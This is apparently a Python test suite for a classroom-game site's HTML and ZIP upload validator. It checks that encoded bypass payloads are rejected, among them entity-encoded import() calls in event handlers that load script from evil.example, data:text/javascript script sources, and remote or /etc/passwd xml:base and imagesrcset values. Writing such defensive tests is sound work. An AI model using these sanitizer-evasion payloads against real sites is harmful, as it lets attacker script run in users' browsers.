"""Wave-2 LOOP-2 Round-2 Lane B: encoding/nesting/parser tricks past HTML policy.

Playwright/Chromium is BLOCKED. Browser parse is stdlib html.parser
(convert_charrefs=True). Round-1 CBG-SEC-013–017 stay pinned in
test_security_gauntlet_w2b_html.py and are not re-reported here.
"""
from __future__ import annotations

import io
import os
import sys
import unicodedata
import unittest
import zipfile
from html.parser import HTMLParser
from pathlib import Path


ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))

os.environ.setdefault("CBG_DEV", "1")
os.environ.setdefault("CBG_SKIP_DOTENV", "1")
os.environ.setdefault("SECRET_KEY", "w2b-r2b-html-gauntlet-secret-key-32")

from app.services.game_validate import (  # noqa: E402
    _safe_member,
    validate_html_document,
    validate_zip_bytes,
)


CHROMIUM_DIFFERENTIAL_STATUS = (
    "BLOCKED: Playwright/Chromium is not a project dependency; html5lib is not "
    "installed. Heuristic = html.parser + html.unescape."
)


def _doc(inner: str) -> str:
    return "<!doctype html><html><body>" + inner + "</body></html>"


def _zip_bytes(files):
    payload = io.BytesIO()
    with zipfile.ZipFile(payload, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, content in files:
            archive.writestr(name, content)
    return payload.getvalue()


LEGITIMATE_HTML = """<!DOCTYPE html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <title>Classroom Quiz</title>
  <link rel="stylesheet" href="styles.css">
  <script type="module" src="game.mjs"></script>
</head>
<body>
  <h1>Classroom Quiz</h1>
  <button onclick="this.textContent='Played'">Play</button>
  <img src="data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'><rect width='1' height='1'/></svg>" alt="">
  <svg xmlns="http://www.w3.org/2000/svg"><circle cx="5" cy="5" r="4"></circle></svg>
  <script>document.body.dataset.ready='1'</script>
</body>
</html>
"""


def _rejected(result, *needles):
    if result.get("ok"):
        return False, "accepted"
    blob = " ".join(result.get("errors") or []).lower()
    missing = [n for n in needles if n.lower() not in blob]
    return (not missing), blob


class _HeuristicParser(HTMLParser):
    """Decoded-attribute oracle for event-handler import()/src= smuggling."""

    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.findings = []

    def handle_startendtag(self, tag, attrs):
        self.handle_starttag(tag, attrs)

    def handle_starttag(self, tag, attrs):
        local = (tag or "").lower().rsplit(":", 1)[-1]
        if local in {
            "iframe", "object", "embed", "base", "frame", "frameset",
            "fencedframe", "portal",
        }:
            self.findings.append(local)
        for name, value in attrs:
            val = value or ""
            compact = "".join(
                ch for ch in val
                if not (ch.isspace() or unicodedata.category(ch) == "Cf")
            ).lower()
            lname = (name or "").lower()
            if lname in {"href", "src", "action", "formaction", "xml:base"} or lname.endswith(":href"):
                if compact.startswith(("javascript:", "vbscript:", "livescript:")):
                    self.findings.append("javascript:")
                if compact.startswith("data:text/javascript") or compact.startswith(
                    "data:application/javascript"
                ):
                    self.findings.append("data-javascript")
                if compact.startswith("http:") or compact.startswith("//"):
                    self.findings.append("insecure-remote")
                if compact.startswith("/") and not compact.startswith("//"):
                    self.findings.append("root-absolute")
            if "import(" in compact and (
                "http:" in compact or "https:" in compact or "//" in compact
            ):
                if "http:" in compact or compact.find("import(") != -1 and "//" in compact:
                    if "http:" in compact or "'//" in val.replace(" ", "").lower() or '"//' in val.replace(" ", "").lower():
                        self.findings.append("handler-import-remote")
            if lname in {"onclick", "onload", "onerror", "onmouseover", "onfocus"}:
                if "http://" in compact or "import('//" in compact or 'import("//' in compact:
                    self.findings.append("handler-import-remote")


def browser_heuristic_findings(html: str) -> list[str]:
    parser = _HeuristicParser()
    try:
        parser.feed(html)
        parser.close()
    except Exception:
        pass
    return list(dict.fromkeys(parser.findings))


class ChromiumBlockTests(unittest.TestCase):
    def test_chromium_and_html5lib_are_blocked_with_reason(self):
        self.assertIn("BLOCKED", CHROMIUM_DIFFERENTIAL_STATUS)
        with self.assertRaises(ModuleNotFoundError):
            __import__("html5lib")


class CbgSec073HandlerEncodedRemoteTests(unittest.TestCase):
    """Entity-encoded http:// and // inside event handlers skip URL-attr scans."""

    def test_entity_protocol_relative_dynamic_import_is_rejected(self):
        html = _doc("<button onclick=\"import('&#47;&#47;evil.example/x.js')\">x</button>")
        heuristic = browser_heuristic_findings(html)
        self.assertIn("handler-import-remote", heuristic)
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        blob = " ".join(result["errors"]).lower()
        self.assertTrue("remote" in blob, result["errors"])

    def test_mutations_of_handler_encoded_remotes_are_rejected(self):
        samples = {
            "http_colon_ent": _doc(
                "<button onclick=\"import('http&#58;//evil.example/x.js')\">x</button>"
            ),
            "http_colon_hex": _doc(
                "<button onclick=\"import('http&#x3a;//evil.example/x.js')\">x</button>"
            ),
            "http_colon_named": _doc(
                "<button onclick=\"import('http&colon;//evil.example/x.js')\">x</button>"
            ),
            "http_letter_ent": _doc(
                "<button onclick=\"import('&#104;ttp://evil.example/x.js')\">x</button>"
            ),
            "onload": _doc(
                "<body onload=\"import('&#47;&#47;evil.example/x.js')\">x</body>"
            ),
            "onmouseover": _doc(
                "<div onmouseover=\"import('&#47;&#47;evil.example/m.js')\">x</div>"
            ),
            "onerror_import": _doc(
                "<img src='ok.png' onerror=\"import('http&#58;//evil.example/x.js')\">"
            ),
            "double_quoted": _doc(
                '<button onclick="import(&quot;&#47;&#47;evil.example/x.js&quot;)">x</button>'
            ),
            "template_literal": _doc(
                "<button onclick=\"import(`&#47;&#47;evil.example/x.js`)\">x</button>"
            ),
            "location_slashes": _doc(
                "<button onclick=\"location='&#47;&#47;evil.example/'\">x</button>"
            ),
            "location_href_http": _doc(
                "<button onclick=\"location.href='http&#58;//evil.example/'\">x</button>"
            ),
            "onpointerdown": _doc(
                "<div onpointerdown=\"import('&#47;&#47;evil.example/x.js')\">x</div>"
            ),
        }
        for label, html in samples.items():
            with self.subTest(label=label):
                result = validate_html_document(html)
                self.assertFalse(result["ok"], (label, result))
                blob = " ".join(result["errors"]).lower()
                self.assertTrue("remote" in blob, (label, result["errors"]))

    def test_zip_html_handler_encoded_import_is_rejected(self):
        payload = _zip_bytes([
            (
                "index.html",
                _doc("<button onclick=\"import('&#47;&#47;evil.example/x.js')\">x</button>"),
            ),
        ])
        result = validate_zip_bytes(payload)
        self.assertFalse(result["ok"], result)

    def test_relative_dynamic_import_in_handler_is_accepted(self):
        html = _doc("<button onclick=\"import('./engine.js')\">x</button>")
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)


class CbgSec074ExecutableDataJavascriptTests(unittest.TestCase):
    """data:text/javascript (and siblings) on script/module/navigable URLs."""

    def test_script_src_data_javascript_is_rejected(self):
        html = _doc('<script src="data:text/javascript,alert(1)"></script>')
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        self.assertTrue(
            any("data:" in item.lower() for item in result["errors"]),
            result["errors"],
        )

    def test_mutations_of_data_javascript_are_rejected(self):
        samples = {
            "app_js": _doc('<script src="data:application/javascript,alert(1)"></script>'),
            "ecma": _doc('<script src="data:text/ecmascript,alert(1)"></script>'),
            "charset": _doc(
                '<script src="data:text/javascript;charset=utf-8,alert(1)"></script>'
            ),
            "base64": _doc(
                '<script src="data:text/javascript;base64,YWxlcnQoMSk="></script>'
            ),
            "module": _doc(
                '<script type="module" src="data:text/javascript,alert(1)"></script>'
            ),
            "importmap": _doc(
                '<script type="importmap">{"imports":{"x":"data:text/javascript,alert(1)"}}</script>'
            ),
            "svg_script_href": _doc(
                '<svg><script href="data:text/javascript,alert(1)"></script></svg>'
            ),
            "svg_script_xlink": _doc(
                "<svg xmlns:xlink='http://www.w3.org/1999/xlink'>"
                "<script xlink:href='data:application/javascript,alert(1)'></script></svg>"
            ),
            "a_href": _doc('<a href="data:text/javascript,alert(1)">x</a>'),
            "formaction": _doc(
                '<form><button formaction="data:text/javascript,alert(1)">x</button></form>'
            ),
            "modulepreload": _doc(
                '<link rel="modulepreload" href="data:text/javascript,alert(1)">'
            ),
            "upper": _doc('<script src="DATA:TEXT/JAVASCRIPT,alert(1)"></script>'),
        }
        for label, html in samples.items():
            with self.subTest(label=label):
                result = validate_html_document(html)
                self.assertFalse(result["ok"], (label, result))
                self.assertTrue(
                    any("data:" in item.lower() for item in result["errors"]),
                    (label, result["errors"]),
                )

    def test_img_svg_data_url_is_still_accepted(self):
        html = _doc(
            "<img src=\"data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'></svg>\" alt=\"\">"
        )
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)

    def test_zip_script_data_javascript_is_rejected(self):
        payload = _zip_bytes([
            ("index.html", _doc('<script src="data:text/javascript,alert(1)"></script>')),
        ])
        result = validate_zip_bytes(payload)
        self.assertFalse(result["ok"], result)


class CbgSec075XmlBaseRemoteTests(unittest.TestCase):
    """xml:base is a URL; HTTP / // / root-absolute must use the same policy as href."""

    def test_xml_base_http_is_rejected(self):
        html = _doc('<svg xml:base="http://evil.example/"><image href="x.png"/></svg>')
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        blob = " ".join(result["errors"]).lower()
        self.assertTrue("remote" in blob, result["errors"])

    def test_mutations_of_xml_base_are_rejected(self):
        samples = {
            "proto_rel": _doc('<svg xml:base="//evil.example/"></svg>'),
            "root_abs": _doc('<svg xml:base="/etc/passwd"></svg>'),
            "entity_http": _doc(
                '<svg xml:base="&#104;&#116;&#116;&#112;://evil.example/"></svg>'
            ),
            "html_xml_base": _doc('<div xml:base="http://evil.example/">x</div>'),
            "newline_http": _doc('<svg xml:base="http:\n//evil.example/"></svg>'),
            "xlink_base": _doc(
                '<svg xmlns:xlink="http://www.w3.org/1999/xlink" '
                'xlink:base="http://evil.example/"></svg>'
            ),
            "zip_svg": None,
        }
        for label, html in samples.items():
            if label == "zip_svg":
                continue
            with self.subTest(label=label):
                result = validate_html_document(html)
                self.assertFalse(result["ok"], (label, result))

    def test_zip_svg_xml_base_http_is_rejected(self):
        payload = _zip_bytes([
            ("index.html", _doc("<img src='icon.svg'>")),
            (
                "icon.svg",
                "<svg xmlns='http://www.w3.org/2000/svg' xml:base='http://evil.example/'>"
                "<image href='x.png'/></svg>",
            ),
        ])
        result = validate_zip_bytes(payload)
        self.assertFalse(result["ok"], result)

    def test_svg_xmlns_http_is_still_accepted(self):
        result = validate_html_document(
            _doc('<svg xmlns="http://www.w3.org/2000/svg"><circle cx="1" cy="1" r="1"/></svg>')
        )
        self.assertTrue(result["ok"], result)


class CbgSec076UnicodeErrorLeakageTests(unittest.TestCase):
    """Validator exceptions on weird Unicode must not escape as unhandled errors."""

    def test_lone_surrogate_does_not_raise(self):
        html = "<!doctype html><html><body>" + "\ud800" + "</body></html>"
        try:
            result = validate_html_document(html)
        except Exception as exc:  # pragma: no cover - the bug is the raise
            self.fail(f"validate_html_document raised {type(exc).__name__}: {exc}")
        self.assertFalse(result["ok"], result)
        blob = " ".join(result["errors"]).lower()
        self.assertTrue("unicode" in blob or "invalid" in blob, result["errors"])

    def test_surrogate_in_attribute_does_not_raise_or_smuggle_javascript(self):
        html = _doc('<a href="\ud800javascript:alert(1)">x</a>')
        try:
            result = validate_html_document(html)
        except Exception as exc:
            self.fail(f"validate_html_document raised {type(exc).__name__}: {exc}")
        self.assertFalse(result["ok"], result)

    def test_safe_member_surrogate_does_not_raise(self):
        try:
            safe = _safe_member("\ud800index.html")
        except Exception as exc:
            self.fail(f"_safe_member raised {type(exc).__name__}: {exc}")
        self.assertIsNone(safe)

    def test_entity_surrogate_javascript_still_rejected(self):
        html = _doc('<a href="&#xD800;javascript:alert(1)">x</a>')
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)


class CbgSec077ImageSrcsetRemoteTests(unittest.TestCase):
    """imagesrcset is a fetch URL list; substring srcset= must not be required."""

    def test_imagesrcset_http_is_rejected(self):
        html = _doc(
            '<link rel="preload" as="image" imagesrcset="http://evil.example/x.png 1x">'
        )
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        blob = " ".join(result["errors"]).lower()
        self.assertTrue("remote" in blob, result["errors"])

    def test_mutations_of_imagesrcset_are_rejected(self):
        samples = {
            "proto_rel": _doc(
                '<link rel="preload" as="image" imagesrcset="//evil.example/x.png 1x">'
            ),
            "entity_http": _doc(
                '<link rel="preload" as="image" '
                'imagesrcset="&#104;&#116;&#116;&#112;://evil.example/x.png 1x">'
            ),
            "second_candidate": _doc(
                '<link rel="preload" as="image" imagesrcset="ok.png 1x, http://evil.example/x.png 2x">'
            ),
            "root_abs": _doc(
                '<link rel="preload" as="image" imagesrcset="/etc/passwd 1x">'
            ),
        }
        for label, html in samples.items():
            with self.subTest(label=label):
                result = validate_html_document(html)
                self.assertFalse(result["ok"], (label, result))
                blob = " ".join(result["errors"]).lower()
                self.assertTrue("remote" in blob or "relative" in blob, (label, result["errors"]))

    def test_img_srcset_http_still_rejected(self):
        html = _doc('<img src="ok.png" srcset="http://evil.example/x.png 1x">')
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)

    def test_https_imagesrcset_is_warning_not_error(self):
        html = _doc(
            '<link rel="preload" as="image" imagesrcset="https://cdn.example/x.png 1x">'
        )
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)
        self.assertTrue(
            any("remote https" in item.lower() for item in result["warnings"]),
            result["warnings"],
        )


class SubstringClassifierAndCommentTests(unittest.TestCase):
    """iframe vs iframefoo; javascript: in comments is fail-closed, not executable."""

    def test_iframefoo_is_not_classified_as_iframe(self):
        html = _doc('<iframefoo src="https://evil.example/"></iframefoo>')
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)
        self.assertNotIn("iframe", browser_heuristic_findings(html))

    def test_iframe_element_is_still_rejected(self):
        html = _doc('<iframe src="https://evil.example/"></iframe>')
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)

    def test_javascript_in_html_comment_is_fail_closed(self):
        html = _doc("<!-- javascript:alert(1) -->")
        result = validate_html_document(html)
        self.assertFalse(result["ok"], result)
        self.assertTrue(
            any("javascript:" in item.lower() for item in result["errors"]),
            result["errors"],
        )


class ZipMemberReadAndPreviewNameTests(unittest.TestCase):
    def test_crc_mismatch_html_member_is_rejected_not_raised(self):
        payload = bytearray(_zip_bytes([("index.html", _doc("<h1>ok</h1>"))]))
        name_len = int.from_bytes(payload[26:28], "little")
        payload[30 + name_len + 20] ^= 0x20
        try:
            result = validate_zip_bytes(bytes(payload))
        except Exception as exc:
            self.fail(f"validate_zip_bytes raised {type(exc).__name__}: {exc}")
        self.assertFalse(result["ok"], result)

    def test_preview_session_wrapper_is_forbidden_path_not_html_script(self):
        payload = _zip_bytes([
            ("_PREVIEW_SESSION/index.html", _doc("<h1>classroom</h1>")),
        ])
        result = validate_zip_bytes(payload)
        self.assertFalse(result["ok"], result)
        blob = " ".join(result["errors"]).lower()
        self.assertTrue("unsafe" in blob or "forbidden" in blob, result["errors"])


class FormActionCspResidualTests(unittest.TestCase):
    def test_https_form_action_is_allowed_by_validator(self):
        html = _doc(
            "<form action='https://classboardgames.com/dashboard'><button>x</button></form>"
        )
        result = validate_html_document(html)
        self.assertTrue(result["ok"], result)

    def test_player_csp_still_blocks_forms(self):
        import inspect
        from app.routes import api_play

        source = inspect.getsource(api_play._game_document_csp)
        self.assertIn("form-action 'none'", source)
        # D101: a form's Submit reaches the game's own code; form-action 'none' still stops every form from sending.
        self.assertIn('"sandbox allow-scripts allow-pointer-lock allow-forms; "', source)


class DifferentialHarnessRound2Tests(unittest.TestCase):
    CORPUS = {
        "handler_import_slashes": _doc(
            "<button onclick=\"import('&#47;&#47;evil.example/x.js')\">x</button>"
        ),
        "script_data_js": _doc('<script src="data:text/javascript,alert(1)"></script>'),
        "xml_base_http": _doc('<svg xml:base="http://evil.example/"></svg>'),
        "imagesrcset_http": _doc(
            '<link rel="preload" as="image" imagesrcset="http://evil.example/x.png 1x">'
        ),
        "legit": LEGITIMATE_HTML,
    }

    def test_heuristic_hits_are_rejected_by_server(self):
        for label, html in self.CORPUS.items():
            with self.subTest(label=label):
                heuristic = browser_heuristic_findings(html)
                result = validate_html_document(html)
                if heuristic and label != "legit":
                    self.assertFalse(
                        result["ok"],
                        f"{label}: heuristic {heuristic} but server accepted {result}",
                    )

    def test_legitimate_classroom_game_is_accepted(self):
        result = validate_html_document(LEGITIMATE_HTML)
        self.assertTrue(result["ok"], result)


if __name__ == "__main__":
    unittest.main()
